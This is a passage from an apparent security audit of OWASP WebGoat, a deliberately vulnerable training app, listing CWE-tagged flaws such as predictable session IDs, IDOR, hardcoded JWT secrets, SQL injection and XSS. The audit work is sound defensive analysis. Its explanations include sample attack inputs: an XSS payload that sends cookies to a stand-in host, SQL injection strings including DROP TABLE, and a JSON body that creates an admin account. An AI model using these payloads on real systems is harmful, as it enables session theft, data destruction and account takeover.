verify the class *before* invoking `readObject()` (e.g. using a validating `ObjectInputStream` override of `resolveClass`).

## src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java

### [CRITICAL] Session identifiers are enumerable (sequential counter + timestamp)
- **File**: `src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java:29`
- **CWE**: CWE-330
- **Evidence**:
```
  private static final Supplier<String> GENERATE_SESSION_ID =
      () -> ++id + "-" + Instant.now().toEpochMilli();
```
- **Explanation**: Every session token is `"<counter>-<epoch millis>"`. The counter part only increases by 1 per issued session, and the timestamp part has only millisecond granularity, so the entire ID space for any given moment is a handful of values. An attacker who knows (or can guess) a single valid token — or merely the approximate wall-clock time of the victim's login — can enumerate the small set of neighbouring candidates and present one to `authenticate()`, which happily sets `authenticated = true` for *any* ID found in the global `sessions` queue (line 40‑44). Result: full session hijack / account takeover with no credentials, and no per-user binding to prevent the stolen token being used from the attacker's own machine.

### [HIGH] Session ID counter seeded from non-cryptographic `java.util.Random`
- **File**: `src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java:25`
- **CWE**: CWE-338
- **Evidence**:
```
  private static long id = new Random().nextLong() & Long.MAX_VALUE;
```
- **Explanation**: The starting value of the token counter comes from `java.util.Random`, a 48-bit LCG seeded from `System.nanoTime()` and explicitly documented as *not* cryptographically secure. Because tokens are then produced with `++id`, observing two issued tokens reveals the stride and lets an attacker reconstruct/forecast subsequent tokens; even a single leaked seed allows offline replay of the whole future sequence. Tokens used for authentication must come from a CSPRNG (`SecureRandom` with ≥128 bits of entropy), which is not done here.

### [MEDIUM] Authentication granted to any globally known session ID with no expiry, revocation or user binding
- **File**: `src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java:40`
- **CWE**: CWE-287
- **Evidence**:
```
    if (StringUtils.isNotEmpty(authentication.getId())
        && sessions.contains(authentication.getId())) {
      authentication.setAuthenticated(true);
      return authentication;
    }
```
- **Explanation**: A request-supplied `id` is trusted as proof of authentication purely because it appears in a process-wide `Queue<String>` of all issued IDs. There is no association between a session and a principal, no idle/absolute timeout, and no logout/invalidation path — IDs stay valid indefinitely and are only ever dropped when the 50‑entry FIFO cap is reached (`addSession`, line 64). Any token leaked via logs, referrer headers, XSS, or the enumeration above yields a permanent, transferable authenticated identity (session hijacking that cannot be mitigated by the user changing nothing but the browser).

### [MEDIUM] Unsynchronized shared session store in an application-scoped bean
- **File**: `src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java:24`
- **CWE**: CWE-362
- **Evidence**:
```
@ApplicationScope
@Component
public class HijackSessionAuthenticationProvider implements AuthenticationProvider<Authentication> {

  private Queue<String> sessions = new LinkedList<>();
```
- **Explanation**: The bean is a singleton shared by all request threads, yet the session list is a plain `LinkedList` mutated concurrently (`sessions.contains`, `sessions.remove`, `sessions.add`) with no locking and a check-then-act pattern (`if (sessions.size() >= MAX_SESSIONS) sessions.remove();` followed by `add`). Concurrent mutation can corrupt `LinkedList`'s internal `next`/`prev` pointers or throw, causing valid sessions to silently vanish (denial of service for legitimate users) or the size cap / eviction logic to misbehave, and the non-atomic `id` increment on line 30 can hand out duplicate tokens, letting two users collide on the same "session". The store must be a concurrent structure (or guarded) with atomic size/eviction handling.

## src/main/java/org/owasp/webgoat/lessons/idor/IDOREditOtherProfile.java

### [HIGH] Insecure Direct Object Reference in Profile Update (Broken Access Control)
- **File**: `src/main/java/org/owasp/webgoat/lessons/idor/IDOREditOtherProfile.java:40`
- **CWE**: CWE-639
- **Evidence**:
```
  @PutMapping(path = "/IDOR/profile/{userId}", consumes = "application/json")
  @ResponseBody
  public AttackResult completed(
      @PathVariable("userId") String userId, @RequestBody UserProfile userSubmittedProfile) {

    String authUserId = (String) userSessionData.getValue("idor-authenticated-user-id");
    // this is where it starts ... accepting the user submitted ID and assuming it will be the
    // as the logged in userId and not checking for proper authorization
    // Certain roles can sometimes edit others' profiles, but we shouldn't just assume that and let
    // everyone, right?
    // Except that this is a vulnerable app ... so we will
    UserProfile currentUserProfile = new UserProfile(userId);
    if (userSubmittedProfile.getUserId() != null
        && !userSubmittedProfile.getUserId().equals(authUserId)) {
      // let's get this started ...
      currentUserProfile.setColor(userSubmittedProfile.getColor());
      currentUserProfile.setRole(userSubmittedProfile.getRole());
      // we will persist in the session object for now in case we want to refer back or use it later
      userSessionData.setValue("idor-updated-other-profile", currentUserProfile);
```
- **Explanation**: The `userId` used to build the target `UserProfile` comes straight from the URL path (`/IDOR/profile/{userId}`) and is never compared with the authenticated identity (`authUserId` read from the session at line 45). The only check performed is `!userSubmittedProfile.getUserId().equals(authUserId)`, which tests a value supplied by the attacker in the JSON body rather than the identity actually acting on the request. Any authenticated (or, depending on the global filter config, potentially anonymous) caller can therefore issue `PUT /IDOR/profile/<victim-id>` with an arbitrary body and modify another user's profile attributes (`color`, `role`), with the result persisted via `userSessionData.setValue("idor-updated-other-profile", ...)`. Because the profile carries a `role` attribute, this is a direct path to horizontal (and, with `role <= 1`, vertical) privilege manipulation: an attacker enumerates/guesses numeric user IDs in the path and rewrites other users' profiles, which is the classic IDOR/authorization-bypass impact.

### [MEDIUM] Mass Assignment of Privileged `role` Attribute from Request Body
- **File**: `src/main/java/org/owasp/webgoat/lessons/idor/IDOREditOtherProfile.java:56`
- **CWE**: CWE-915
- **Evidence**:
```
      currentUserProfile.setColor(userSubmittedProfile.getColor());
      currentUserProfile.setRole(userSubmittedProfile.getRole());
      // we will persist in the session object for now in case we want to refer back or use it later
      userSessionData.setValue("idor-updated-other-profile", currentUserProfile);
```
- **Explanation**: The `role` field is bound directly from the attacker-controlled JSON body onto the persisted profile object with no allow-listing of updatable fields and no authorization check on whether the caller is permitted to change a role at all. The success branch at lines 59–65 (`currentUserProfile.getRole() <= 1 && color equalsIgnoreCase "red"`) explicitly rewards the caller for supplying a low (privileged) role value, confirming that `role` is a security-relevant attribute. An attacker can simply add `"role": <low value>` to the request payload to set/escalate the role stored in the session-backed profile, and can likewise set `role` for arbitrary other user IDs given the missing ownership check. Mass assignment of security-sensitive fields should be prevented by binding only non-privileged DTO fields and deriving `role` from server-side state.

## src/main/java/org/owasp/webgoat/lessons/idor/IDORViewOtherProfile.java

### [HIGH] Broken Access Control (IDOR) — profile retrieved via user-controlled `userId` path variable
- **File**: `src/main/java/org/owasp/webgoat/lessons/IDORViewOtherProfile.java:43`
- **CWE**: CWE-639 (Authorization Bypass Through User-Controlled Key) / CWE-862 (Missing Authorization Check)
- **Evidence**:
```java
  @GetMapping(
      path = "/IDOR/profile/{userId}",
      produces = {"application/json"})
  @ResponseBody
  public AttackResult completed(@PathVariable("userId") String userId) {

    Object obj = userSessionData.getValue("idor-authenticated-as");
    if (obj != null && obj.equals("tom")) {
      // going to use session auth to view this one
      String authUserId = (String) userSessionData.getValue("idor-authenticated-user-id");
      if (userId != null && !userId.equals(authUserId)) {
        // on the right track
        UserProfile requestedProfile = new UserProfile(userId);
        // secure code would ensure there was a horizontal access control check prior to dishing up
        // the requested profile
        if (requestedProfile.getUserId() != null
            && requestedProfile.getUserId().equals("2342388")) {
          return success(this)
              .feedback("idor.view.profile.success")
              .output(requestedProfile.profileToMap().toString())
              .build();
```
- **Explanation**: The handler takes the profile identifier straight from the URL path and builds/returns the `UserProfile` for it without any check that the currently authenticated session is actually entitled to read that record. The only "check" performed is that the session user is `tom` and that the requested id differs from the caller's own id (`!userId.equals(authUserId)`) — this is an anti-authorization test, not an access-control decision. Consequently any authenticated attacker can simply change the `{userId}` segment of `GET /IDOR/profile/{userId}` and the server will load and render another user's profile in the JSON `output` field. Because the identifier is a predictable, enumerable numeric string, an attacker can walk the id space and harvest other users' personal data (horizontal privilege escalation / insecure direct object reference). The fix is to derive the requested user id from the authenticated session (or to verify that the session's user id/roles own or may view the requested record) before any profile data is constructed or emitted.

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java

### [HIGH] Hardcoded credentials and JWT signing secret in source
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:45`
- **CWE**: CWE-798
- **Evidence**:
```
  public static final String PASSWORD = "bm5nhSkxCXZkKRy4";
  private static final String JWT_PASSWORD = "bm5n3SkxCX4kKRy4";
```
- **Explanation**: The authentication password for the `/JWT/refresh/login` endpoint and the HMAC‑512 signing key used to sign/verify all access tokens are compiled into the class as constants. Anyone with read access to the repository — or anyone who obtains the deployed artifact and runs `strings`/decompiles `JWTRefreshEndpoint.class` — recovers `JWT_PASSWORD`. With that key an attacker can forge a fully valid HS512 token with arbitrary claims (`{"user":"Tom","admin":"true"}`), which `/JWT/refresh/checkout` and `/JWT/refresh/newToken` will accept via `Jwts.parser().setSigningKey(JWT_PASSWORD)`, completely bypassing the login check on line 61. The same constant also allows unlimited authentication as the hardcoded user.

### [MEDIUM] Issued access tokens never expire (and iat computed incorrectly)
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:71`
- **CWE**: CWE-613
- **Evidence**:
```
            .setIssuedAt(new Date(System.currentTimeMillis() + TimeUnit.DAYS.toDays(10)))
```
- **Explanation**: No `setExpiration(...)`/`setIssuedAt`-based TTL is ever configured, so every `access_token` returned is valid forever. A token leaked through logs, proxies, browser history orReferer headers can be replayed indefinitely against `/JWT/refresh/checkout` and `/JWT/refresh/newToken`, and there is no way to revoke it. Additionally `TimeUnit.DAYS.toDays(10)` converts *days to days* and returns `10`, so the claim is `now + 10 milliseconds`, not ten days — the token is issued in the future, defeating any `nbf`/issuance-time sanity checking a relying party might add later. The refresh tokens in `validRefreshTokens` are likewise never expired or pruned, so a stolen refresh token stays replayable until consumed.

### [MEDIUM] Race condition in single-use refresh token revocation (token replay)
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:131`
- **CWE**: CWE-367
- **Evidence**:
```
      } else if (validRefreshTokens.contains(refreshToken)) {
        validRefreshTokens.remove(refreshToken);
        return ok(createNewTokens(user));
```
- **Explanation**: The check-and-revoke pair is not atomic and the backing store is a plain `static ArrayList` mutated from concurrent request threads. An attacker (or victim) who has captured a refresh token can fire several parallel `POST /JWT/refresh/newToken` requests; all of them can observe `contains(...) == true` before any `remove(...)` executes, so the "single-use" token is redeemed multiple times and mints multiple new token pairs. The same non-synchronized mutation can lose `remove` updates entirely (list corruption from concurrent `ArrayList` writes), leaving revoked tokens valid — i.e. a stolen refresh token is not reliably revoked.

### [LOW] Unbounded, never-pruned static refresh token store (memory exhaustion)
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:77`
- **CWE**: CWE-400
- **Evidence**:
```
    String refreshToken = RandomStringUtils.randomAlphabetic(20);
    validRefreshTokens.add(refreshToken);
```
- **Explanation**: Every successful login appends an entry to a `static` list that is only ever reduced by a successful `newToken` call and never expires or is size-capped. Because the login credentials are hardcoded and public (see above), an unauthenticated-rate-limited attacker can loop `POST /JWT/refresh/login` to grow the list without bound, exhausting heap in the JVM and causing a denial of service for the whole application. The same list is a global, shared secret store, so refresh tokens issued to one user are accepted for any user's session in `newToken`.

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java

### [HIGH] Hardcoded, dictionary-based JWT signing secret (brute-forceable HMAC key)
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java:34`
- **CWE**: CWE-798 (also CWE-321)
- **Evidence**:
```java
  public static final String[] SECRETS = {
    "victory", "business", "available", "shipping", "washington"
  };
  public static final String JWT_SECRET =
      TextCodec.BASE64.encode(SECRETS[new Random().nextInt(SECRETS.length)]);
```
- **Explanation**: The HS256 signing key is one of five hardcoded English words, base64-encoded verbatim (`dmljdG9yeQ==`, etc.). An attacker who obtains any valid token (from `/JWT/secret/gettoken`, which requires no authentication) can run an offline brute force / dictionary attack against it in milliseconds — the entire keyspace is 5 candidates, and even a full wordlist run succeeds instantly. Once the key is recovered the attacker can mint tokens signed with the legitimate key, setting `username`, `Role`, `Email`, `sub`, etc. arbitrarily. Because the key is a `static final` shared by the whole application, forging a key-valid token with `username = "WebGoat"` satisfies the check in `login()` and constitutes authentication/authorization bypass. There is also no rate limiting or attempt throttling anywhere on `/JWT/secret`, so the guessing can be done online as well.

### [MEDIUM] JWT key material selected with a non-cryptographic PRNG
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java:38`
- **CWE**: CWE-330 (Use of Insufficiently Random Values)
- **Evidence**:
```java
  public static final String JWT_SECRET =
      TextCodec.BASE64.encode(SECRETS[new Random().nextInt(SECRETS.length)]);
```
- **Explanation**: `java.util.Random` is a linear congruential generator, not a CSPRNG; its default seed is derived from `System.nanoTime()` and, given a handful of outputs (or the observable token/secret usage), the internal state can be recovered and replayed. Even without state recovery, the selection space is only 5 values, so the effective entropy is < 3 bits instead of the 256+ bits required for an HMAC-SHA256 key. The correct construction is `Jwts.SIG.HS256.key().build()` / `KeyGenerator` backed by `SecureRandom`, with the key held in a secret store rather than in source.

### [LOW] Internal parser exception details reflected to the caller
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java:77`
- **CWE**: CWE-209 (Generation of Error Message Containing Sensitive Information)
- **Evidence**:
```java
    } catch (Exception e) {
      return failed(this).feedback("jwt-invalid-token").output(e.getMessage()).build();
    }
```
- **Explanation**: `e.getMessage()` from the JWT parser (and from any other exception thrown while handling the caller-supplied `token` parameter) is echoed straight back in the response body. This leaks library version/internal parser behaviour that assists an attacker in fingerprinting and tuning forgery attempts (e.g. distinguishing "expired", "bad signature", "malformed", key-decoding errors), and it returns attacker-controlled token fragments unsanitised into the response. The reflected value should be replaced by a fixed, generic message with the detail logged server-side only.

### [MEDIUM] Client-supplied JWT claims treated as authenticated identity (no server-side user verification)
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java:68`
- **CWE**: CWE-287 (Improper Authentication)
- **Evidence**:
```java
          String user = (String) claims.get("username");

          if (WEBGOAT_USER.equalsIgnoreCase(user)) {
            return success(this).build();
```
- **Explanation**: Authorization decision is made purely from a self-asserted claim in a token presented by the caller. The token is never looked up against a user store, nor is the `Role` claim reconciled with any authoritative source, so possession of *any* key-valid token asserting `username=WebGoat` yields an authenticated/privileged result. Combined with the brute-forceable key above, this gives an unauthenticated attacker a complete identity-forgery path. Identity must be resolved server-side (user lookup / session binding) rather than trusted from token claims alone.

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java

### [CRITICAL] Hard-coded, guessable JWT signing key allows token forgery
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:56`
- **CWE**: CWE-798 (Use of Hard-coded Credentials) / CWE-321 (Use of Hard-coded Cryptographic Key)
- **Evidence**:
```
  public static final String JWT_PASSWORD = TextCodec.BASE64.encode("victory");
```
  ... used for verification in all three endpoints, e.g.:
```
141          Jwt jwt = Jwts.parser().setSigningKey(JWT_PASSWORD).parse(accessToken);
177          Jwt jwt = Jwts.parser().setSigningKey(JWT_PASSWORD).parse(accessToken);
200          Jwt jwt = Jwts.parser().setSigningKey(JWT_PASSWORD).parse(accessToken);
```
- **Explanation**: The HS512 signing secret is a public, hard-coded constant (`base64("victory")`) and is even exposed as a `public static` field. Anyone who reads the source (or simply brute-forces a tiny dictionary against the HS256/HS512 signature) can mint arbitrary tokens with `Jwts.builder().setClaims(claims).signWith(SignatureAlgorithm.HS512, "dmljdG9yeQ==").compact()`. Because `resetVotes()` only trusts the `admin` claim inside such a token, a forged token with `{"admin":"true","user":"Tom"}` passes the authorization check and lets any unauthenticated attacker reset all vote counters (and, more generally, impersonate any user in `getVotes`/`vote`). Impact: complete break of authentication and authorization for the endpoint.

### [HIGH] Substring-based user validation lets an attacker authenticate as any user (including empty)
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:111`
- **CWE**: CWE-287 (Improper Authentication) / CWE-863 (Incorrect Authorization)
- **Evidence**:
```
  private static String validUsers = "TomJerrySylvester";
...
110    public void login(@RequestParam("user") String user, HttpServletResponse response) {
111      if (validUsers.contains(user)) {
```
  Repeated as an authorization decision on the protected endpoints:
```
144          if ("Guest".equals(user) || !validUsers.contains(user)) {
180          if (!validUsers.contains(user)) {
```
- **Explanation**: The "valid user" check is a substring match against the concatenated name list instead of an exact membership test. `String.contains("")` is always `true`, so `GET /JWT/votings/login?user=` (empty, or any fragment such as `oJ`, `rry`, `e`) mints a correctly signed token; the token then satisfies `validUsers.contains(user)` in `getVotes()` and `vote()`, granting the `UserView` payload and vote-write access. There is also no password/credential check at all in `login()`, so any caller can obtain a signed token for an arbitrary user identity. Impact: trivial authentication/authorization bypass and identity impersonation.

### [MEDIUM] JWT has no expiration / no expiry validation — sessions never expire
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:112`
- **CWE**: CWE-613 (Insufficient Session Expiration)
- **Evidence**:
```
112        Claims claims = Jwts.claims().setIssuedAt(Date.from(Instant.now().plus(Duration.ofDays(10))));
113        claims.put("admin", "false");
114        claims.put("user", user);
```
- **Explanation**: Issued tokens contain only `iat` (set 10 days in the *future*) — there is no `exp`/`nbf` claim, and the verifier uses `Jwts.parser().setSigningKey(...)` without any date/time claim validation. A token therefore remains valid forever: it cannot be invalidated by ageing, and a token leaked via logs, proxies, browser history or the non-HttpOnly cookie (below) is a permanent credential. Additionally, the future `iat` breaks any clock-skew based replay detection.

### [MEDIUM] Session token cookie set without HttpOnly / Secure / SameSite
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:120`
- **CWE**: CWE-1004 (Sensitive Cookie Without 'HttpOnly' Flag) / CWE-614 (Sensitive Cookie Without 'Secure' Attribute)
- **Evidence**:
```
120        Cookie cookie = new Cookie("access_token", token);
121        response.addCookie(cookie);
```
- **Explanation**: The bearer authentication token is written as a plain cookie with no `HttpOnly`, no `Secure` and no `SameSite` attribute. Any script running on the origin (XSS anywhere in the app) can read `document.cookie` and exfiltrate the token — which, combined with the absence of an `exp` claim and the hard-coded key, is a permanent, replayable credential. The missing `SameSite` also makes the state-changing `POST /JWT/votings/{title}` requests usable in cross-site request forgery, and the login itself being a `@GetMapping` allows the token to be set via a link/img request (session fixation via crafted URL).

### [LOW] Verbose exception details reflected to the client
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:210`
- **CWE**: CWE-209 (Generation of Error Message Containing Sensitive Information)
- **Evidence**:
```
209        } catch (JwtException e) {
210          return failed(this).feedback("jwt-invalid-token").output(e.toString()).build();
211        }
```
- **Explanation**: `e.toString()` from the JWT parser is placed in the `output` field of the assignment result, which is rendered back to the requester. The message leaks library/class names, parser state and (in some jjwt versions) parts of the malformed token or key configuration, giving an attacker oracle information useful for crafting a forged token or fingerprinting the stack. Errors should be logged server-side and only a generic message returned.

## src/main/java/org/owasp/webgoat/lessons/jwt/claimmisuse/JWTHeaderKIDEndpoint.java

### [CRITICAL] SQL Injection via attacker-controlled JWT `kid` header
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/claimmisuse/JWTHeaderKIDEndpoint.java:76`
- **CWE**: CWE-89
- **Evidence**:
```java
                        public byte[] resolveSigningKeyBytes(JwsHeader header, Claims claims) {
                          final String kid = (String) header.get("kid");
                          try (var connection = dataSource.getConnection()) {
                            ResultSet rs =
                                connection
                                    .createStatement()
                                    .executeQuery(
                                        "SELECT key FROM jwt_keys WHERE id = '" + kid + "'");
```
- **Explanation**: The `kid` value is read directly from the header of an untrusted, unsigned-at-that-point JWT supplied by the caller in the `token` request parameter, and is concatenated verbatim into a SQL statement executed with `createStatement()`. Because the header is base64url-decoded but otherwise never validated, an anonymous attacker can send a token whose `kid` is e.g. `1' UNION SELECT ...--` or `1'; DROP TABLE jwt_keys--`. Depending on the JDBC driver/permissions this allows arbitrary query execution: data exfiltration (dumping all rows of `jwt_keys`, i.e. every signing key, enabling forgery of valid tokens), blind boolean/time-based extraction of other tables, or destructive statements. The attacker does not even need a valid signature — the key resolver runs during parsing, before signature verification. Use a `PreparedStatement` with a bound parameter and validate `kid` against an allow-list.

### [LOW] Verbose database/exception details returned to the client
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/claimmisuse/JWTHeaderKIDEndpoint.java:88`
- **CWE**: CWE-209
- **Evidence**:
```java
          if (errorMessage[0] != null) {
            return failed(this).output(errorMessage[0]).build();
          }
...
        } catch (JwtException e) {
          return failed(this).feedback("jwt-invalid-token").output(e.toString()).build();
        }
```
- **Explanation**: Raw `SQLException.getMessage()` and the full JWT library exception string are echoed back in the HTTP response. Combined with the injectable query above this gives the attacker a direct, in-band error channel to confirm injected syntax/table/column names (and leaks schema details, driver/version and parser internals on malformed tokens), greatly easing exploitation. Errors should be logged server-side and a generic message returned to the client.

## src/main/java/org/owasp/webgoat/lessons/logging/LogBleedingTask.java

### [MEDIUM] Sensitive credential written to application log (Log Bleeding)
- **File**: `src/main/java/org/owasp/webgoat/lessons/logging/LogBleedingTask.java:31`
- **CWE**: CWE-532
- **Evidence**:
```java
    this.password = UUID.randomUUID().toString();
    log.info(
        "Password for Admin: {}",
        Base64.getEncoder().encodeToString(password.getBytes(StandardCharsets.UTF_8)));
```
- **Explanation**: The privileged account password is emitted to the application log at `INFO` level during bean construction. Base64 encoding is an encoding, not encryption — `Base64.getDecoder().decode(...)` recovers the exact secret in one step, so the log entry is effectively plaintext. Anyone who can read the log stream (log aggregation systems, shipped/rotated log files, `docker logs`, CI consoles, crash-dump collectors, support staff, or any log-exposure/log-injection feature elsewhere in the app) obtains the Admin password and can authenticate with `username=Admin&password=<recovered value>` at `/LogSpoofing/log-bleeding`, satisfying the check on line 43 and gaining the lesson's admin-level access. Log files are also frequently world-readable on disk and are commonly included in bug reports and support archives, widening the exposure. Secrets must never be logged; use a secret manager / secure credential store and, if a value must be surfaced for diagnostics, log only an opaque non-reversible identifier.

_No other vulnerabilities found in this file._

## src/main/java/org/owasp/webgoat/lessons/logging/LogSpoofingTask.java

### [HIGH] Reflected XSS via insufficiently filtered `username` echoed back to the browser
- **File**: `src/main/java/org/owasp/webgoat/lessons/logging/LogSpoofingTask.java:27`
- **CWE**: CWE-79
- **Evidence**:
```java
    if (Strings.isEmpty(username)) {
      return failed(this).output(username).build();
    }
    username = username.replace("\n", "<br/>");
    if (username.contains("<p>") || username.contains("<div>")) {
      return failed(this).output("Try to think of something simple ").build();
    }
    if (username.indexOf("<br/>") < username.indexOf("admin")) {
      return success(this).output(username).build();
    }
    return failed(this).output(username).build();
```
- **Explanation**: The `username` request parameter is attacker-controlled and is placed verbatim into the `AttackResult.output`, which Spring serializes and the WebGoat UI injects into the DOM as HTML. The only sanitisation performed is (a) converting `\n` to `<br/>` and (b) a denylist of the exact strings `<p>` and `<div>`. Every other HTML/JS construct passes through, e.g. `username=<img src=x onerror=fetch('//evil.tld?c='+document.cookie)>&password=x`, or `<script>...</script>`, `<svg onload=...>`, `<iframe srcdoc=...>`. Because the payload is rendered inside the victim's authenticated lesson session, the attacker can execute script in that context: steal cookies/session tokens readable by JS, perform actions on behalf of the user via the same-origin WebGoat REST API (including other assignment endpoints), deface the UI, or phish credentials. This is also the log-spoofing primitive the lesson teaches, but from a code-audit standpoint the unescaped reflection is an exploitable XSS (the denylist is trivially bypassable and offers no real protection). The fix is contextual output encoding (escape HTML/JS metacharacters) rather than blacklisting specific tags.

## src/main/java/org/owasp/webgoat/lessons/missingac/DisplayUser.java

### [HIGH] Password hash exposed in admin-facing DTO (sensitive data disclosure)
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/DisplayUser.java:18`
- **CWE**: CWE-522
- **Evidence**:
```java
@Getter
public class DisplayUser {
  // intended to provide a display version of WebGoatUser for admins to view user attributes

  private final String username;
  private final boolean admin;
  private String userHash;

  public DisplayUser(User user, String passwordSalt) {
    this.username = user.getUsername();
    this.admin = user.isAdmin();

    try {
      this.userHash = genUserHash(user.getUsername(), user.getPassword(), passwordSalt);
    } catch (Exception ex) {
      this.userHash = "Error generating user hash";
    }
  }
```
- **Explanation**: `@Getter` generates a public `getUserHash()` accessor, so the derived credential hash is part of the object's serialized/rendered output. This object is explicitly built to be shown to admins ("display version of WebGoatUser for admins"), so every admin view (and any JSON/XML serialization of it) ships the password digest of every account to the browser. An attacker who gains even a low-privileged account that can reach this screen — or who exploits the missing function-level access control this lesson demonstrates — obtains offline-crackable credential material for all users, enabling credential theft and password reuse attacks against other systems. Credential hashes must never be included in a view/response model; only non-secret attributes should be.

### [MEDIUM] Password hashing with single-iteration SHA-256 (insufficient computational effort)
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/DisplayUser.java:33`
- **CWE**: CWE-916
- **Evidence**:
```java
MessageDigest md = MessageDigest.getInstance("SHA-256");
// salting is good, but static & too predictable ... short too for a salt
String salted = password + passwordSalt + username;
// md.update(salted.getBytes("UTF-8")); // Change this to "UTF-16" if needed
byte[] hash = md.digest(salted.getBytes(StandardCharsets.UTF_8));
```
- **Explanation**: Credentials are protected by a single, unkeyed SHA-256 pass. SHA-256 is a fast general-purpose digest (billions of evaluations per second on commodity GPUs/ASICs), so once the digest is disclosed (see the DTO leak above) or the database is read, offline brute force / dictionary / rainbow-table recovery of passwords is trivial, and weak passwords fall almost immediately. Because the construction is a plain `MessageDigest` with no work factor, no memory hardness and no key, no cost parameter can be raised later without invalidating all hashes. Use a purpose-built, tunable, memory-hard password KDF (Argon2id, scrypt, bcrypt, or PBKDF2-HMAC-SHA-256/512 with a high iteration count and per-user random salt).

### [MEDIUM] Static, application-wide predictable password salt
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/DisplayUser.java:35`
- **CWE**: CWE-760
- **Evidence**:
```java
// salting is good, but static & too predictable ... short too for a salt
String salted = password + passwordSalt + username;
```
- **Explanation**: The salt is supplied from a single application-level value (`passwordSalt`) rather than being randomly generated per user, so it is effectively a constant known to anyone who can read the configuration or who has one known plaintext/ciphertext pair. A precomputed rainbow table for that one salt works for *all* accounts at once, and identical passwords across accounts produce identical digests, letting an attacker cluster accounts by password and crack the most common passwords once for every user. The un-delimited concatenation `password + salt + username` additionally makes digest inputs ambiguous (different field boundaries can yield the same string). Generate a unique, cryptographically random salt (≥16 bytes) per user, store it alongside the hash, and pass it through an HMAC-based or memory-hard KDF.

## src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionAC.java

### [MEDIUM] Hardcoded password salts committed to source control
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionAC.java:14`
- **CWE**: CWE-798 (Hardcoded Credentials) / CWE-321 (Use of Hard-coded Cryptographic Key/Salt)
- **Evidence**:
```java
  public static final String PASSWORD_SALT_SIMPLE = "DeliberatelyInsecure1234";
  public static final String PASSWORD_SALT_ADMIN = "DeliberatelyInsecure1235";
```
- **Explanation**: The salts used for password hashing are static string literals compiled into the artifact rather than per-user, randomly generated values stored outside the codebase. Because they are public (in source control and, being `public static final`, inlined into any consumer at compile time), an attacker who obtains the password hashes (DB dump, backup, or an injection/SQL read) can run a single precomputed rainbow/brute-force table against these two known salts and recover every password in the system, instead of having to brute-force each hash individually. The identical salt for every user/tenant also means two users with the same password produce identical hashes, enabling credential correlation and one crack benefitting many accounts. Anyone who can read the repository or the deployed JAR can forge hashes for accounts they choose.

Remediation: never embed keying/salt material in source; generate a unique random salt per credential with a CSPRNG, store it alongside the hash, and use a memory-hard KDF (Argon2id/bcrypt/scrypt/PBKDF2 with per-user salt) with secrets sourced from a configuration vault or environment secret.

## src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java

### [HIGH] Missing function-level authorization on user creation (admin endpoint reachable by any user)
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java:76`
- **CWE**: CWE-862
- **Evidence**:
```java
  @PostMapping(
      path = {"access-control/users", "access-control/users-admin-fix"},
      consumes = "application/json",
      produces = "application/json")
  @ResponseBody
  public User addUser(@RequestBody User newUser) {
    try {
      userRepository.save(newUser);
```
- **Explanation**: The handler is mapped to the administrative path `access-control/users-admin-fix` but performs no identity or role check. Compare with `usersFixed()` (line 65) which resolves `@CurrentUsername` and only proceeds when `currentUser.isAdmin()`, otherwise returning 403. Because the same method serves both paths, any low‑privileged (or unauthenticated, depending on the global filter chain) caller can POST a fully attacker‑controlled `User` JSON body to `POST /WebGoat/access-control/users-admin-fix` and have it persisted by `userRepository.save()`. This is a textbook missing function‑level access control: the attacker creates arbitrary accounts, and combined with the mass‑assignment issue below, can mint an administrator account and take over the privileged functionality the "fix" endpoint was supposed to protect.

### [HIGH] Mass assignment of privileged fields when creating a user (`admin` flag)
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java:81`
- **CWE**: CWE-915
- **Evidence**:
```java
  public User addUser(@RequestBody User newUser) {
    try {
      userRepository.save(newUser);
      return newUser;
```
- **Explanation**: The entity is bound directly from the request body with no allow‑listing of settable fields and no server‑side forcing of `admin = false`. The `User` domain object carries an `admin` property (used at line 67: `currentUser.isAdmin()`), so an attacker sends:
  `{"username":"evil","password":"evil","firstName":"e","lastName":"e","admin":true}`
  to `POST /WebGoat/access-control/users` and obtains a persistent administrator account. That account can then call `GET access-control/users-admin-fix`, which returns every user's password hash derived with the admin salt (line 70) — full compromise of the privileged area. Any other client‑supplied field on `User` (id, roles, etc.) is equally writable, and duplicate/overwriting ids can corrupt or clobber existing records.

